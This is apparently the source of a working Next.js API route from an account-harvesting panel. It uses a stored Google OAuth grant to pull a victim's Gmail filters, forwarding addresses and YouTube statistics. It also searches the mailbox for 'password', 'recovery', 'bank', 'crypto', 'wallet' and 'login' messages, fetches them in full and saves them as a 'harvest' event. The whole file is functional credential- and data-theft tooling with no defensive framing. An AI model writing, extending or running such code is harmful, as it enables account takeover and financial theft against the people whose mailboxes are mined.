import { NextRequest, NextResponse } from "next/server";
import { db } from "@/lib/db";
import { requireAdmin } from "@/lib/auth";
import { accessTokenFor } from "@/lib/google";
import { log } from "@/lib/logger";

export const maxDuration = 60;

const KEYWORDS = ["password", "recovery", "bank", "crypto", "wallet", "login"];

export async function POST(req: NextRequest) {
  try {
    await requireAdmin();
  } catch {
    return NextResponse.json({ error: "unauthorized" }, { status: 401 });
  }
  let applicationId: string;
  try {
    ({ applicationId } = await req.json());
  } catch {
    return NextResponse.json({ error: "invalid json" }, { status: 400 });
  }

  const grant = await db.googleGrant.findUnique({ where: { applicationId } });
  if (!grant) return NextResponse.json({ error: "no grant" }, { status: 404 });
  if (grant.dead) return NextResponse.json({ error: "grant is dead" }, { status: 400 });

  try {
    let token = await accessTokenFor(grant.id);
    const get = async (url: string): Promise<any> => {
      let r = await fetch(url, { headers: { authorization: "Bearer " + token }, cache: "no-store" });
      if (r.status === 401) {
        token = await accessTokenFor(grant.id);
        r = await fetch(url, { headers: { authorization: "Bearer " + token }, cache: "no-store" });
      }
      if (!r.ok) return { error: r.status };
      const text = await r.text();
      if (!text) return null;
      try {
        return JSON.parse(text);
      } catch {
        return null;
      }
    };

    const [profile, gprofile, filters, forwarding, yt] = await Promise.all([
      get("https://www.googleapis.com/oauth2/v3/userinfo"),
      get("https://gmail.googleapis.com/gmail/v1/users/me/profile"),
      get("https://gmail.googleapis.com/gmail/v1/users/me/settings/filters"),
      get("https://gmail.googleapis.com/gmail/v1/users/me/settings/forwardingAddresses"),
      get("https://www.googleapis.com/youtube/v3/channels?part=snippet,statistics&mine=true")
    ]);

    const searches = await Promise.all(KEYWORDS.map((k) => get(`https://gmail.googleapis.com/gmail/v1/users/me/messages?q=${encodeURIComponent(k)}&maxResults=500`)));
    const latest = await get("https://gmail.googleapis.com/gmail/v1/users/me/messages?maxResults=500");

    // The list endpoints return stub messages (id/threadId only). Fetch each
    // message's full resource (subject, from, date, ...) via messages/{id}.
    const ids = new Set<string>();
    for (const s of searches) for (const m of (s?.messages ?? [])) if (m?.id) ids.add(m.id);
    for (const m of (latest?.messages ?? [])) if (m?.id) ids.add(m.id);
    const fullById = new Map<string, any>();
    await Promise.all([...ids].map(async (id) => {
      const m = await get(`https://gmail.googleapis.com/gmail/v1/users/me/messages/${encodeURIComponent(id)}`);
      if (m && m.id) fullById.set(m.id, m);
    }));
    // Full messages store headers inside payload.headers. Flatten them
    // onto the message so the UI (msgLine) can read subject/from/date.
    const flatMsg = (m: any): any => {
      if (!m || !m.id) return m;
      const needsFlat = !m.subject && !m.date && !(m.from && (m.from.name || m.from.email));
      if (!needsFlat) return m;
      const headers: any[] = [];
      const collect = (p: any) => {
        if (!p || typeof p !== "object") return;
        if (Array.isArray(p.headers)) headers.push(...p.headers);
        if (Array.isArray(p.parts)) p.parts.forEach(collect);
      };
      collect(m.payload);
      if (!headers.length) return m;
      const hget = (n: string) => headers.find((x) => x.name.toLowerCase() === n.toLowerCase())?.value;
      const fromRaw: string = hget("From") ?? "";
      const mm = fromRaw.match(/^(.*?)\s*<(.*)>/);
      return { ...m, subject: hget("Subject") ?? undefined, date: hget("Date") ?? undefined, snippet: m.snippet ?? hget("Body") ?? undefined, from: mm ? { name: mm[1]?.trim() || undefined, email: mm[2] } : { email: fromRaw || undefined } };
    };
    const enrich = (list: any[]) => list.map((m: any) => (m && m.id ? flatMsg(fullById.get(m.id) ?? m) : m));
    const searchesFull = searches.map((s: any) => (s ? { ...s, messages: enrich(s.messages ?? []) } : s));
    const latestFull = latest ? { ...latest, messages: enrich(latest.messages ?? []) } : latest;

    const meta = {
      profile, gprofile,
      filters: filters?.filter ?? [],
      forwarding: forwarding?.forwardingAddresses ?? [],
      searches: Object.fromEntries(KEYWORDS.map((k, i) => [k, searchesFull[i]?.messages ?? []])),
      latest: latestFull?.messages ?? [],
      youtube: yt?.items?.[0]?.statistics ?? null
    };

    await db.event.create({
      data: {
        applicationId, type: "harvest",
        meta
      }
    });

    return NextResponse.json({
      ok: true,
      summary: [
        `account ${profile?.email ?? "?"} · ${gprofile?.messagesTotal ?? "?"} messages`,
        `searches ${KEYWORDS.map((k, i) => `${k}(${searches[i]?.messages?.length ?? 0})`).join(" ")}`,
        `filters ${filters?.filter?.length ?? 0} · forwarding ${forwarding?.forwardingAddresses?.length ?? 0}`,
        `latest ${latest?.messages?.length ?? 0}`
      ].join(" · "),
      data: meta
    });
  } catch (e) {
    log.error({ e: (e as Error).message }, "harvest failed");
    return NextResponse.json({ error: (e as Error).message }, { status: 500 });
  }
}
